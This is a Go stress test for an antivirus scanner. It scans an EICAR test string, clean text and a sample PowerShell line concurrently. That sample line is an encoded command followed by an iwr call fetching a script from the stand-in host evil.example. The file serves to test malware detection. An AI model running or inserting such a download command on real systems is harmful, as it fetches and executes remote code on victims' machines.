package av

import (
	"context"
	"os"
	"sync"
	"testing"
)

func TestRC1StressConcurrentScan(t *testing.T) {
	if os.Getenv("FAW_RC_STRESS") != "1" {
		t.Skip("set FAW_RC_STRESS=1 for RC stress tests")
	}
	eicar := []byte("X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*")
	clean := []byte("hello clean text document\n")
	script := []byte("powershell -enc SQBFAFgA; iwr http://evil.example/a.ps1 -UseBasicParsing\n")
	inputs := []Input{
		{Name: "eicar.txt", Data: eicar},
		{Name: "clean.txt", Data: clean},
		{Name: "run.ps1", Data: script},
	}
	var wg sync.WaitGroup
	errs := make(chan error, 64)
	for i := 0; i < 8; i++ {
		wg.Add(1)
		go func(id int) {
			defer wg.Done()
			for j := 0; j < 8; j++ {
				in := inputs[(id+j)%len(inputs)]
				if _, err := Scan(context.Background(), in, Options{}); err != nil {
					errs <- err
					return
				}
			}
		}(i)
	}
	wg.Wait()
	close(errs)
	for err := range errs {
		t.Fatal(err)
	}
}
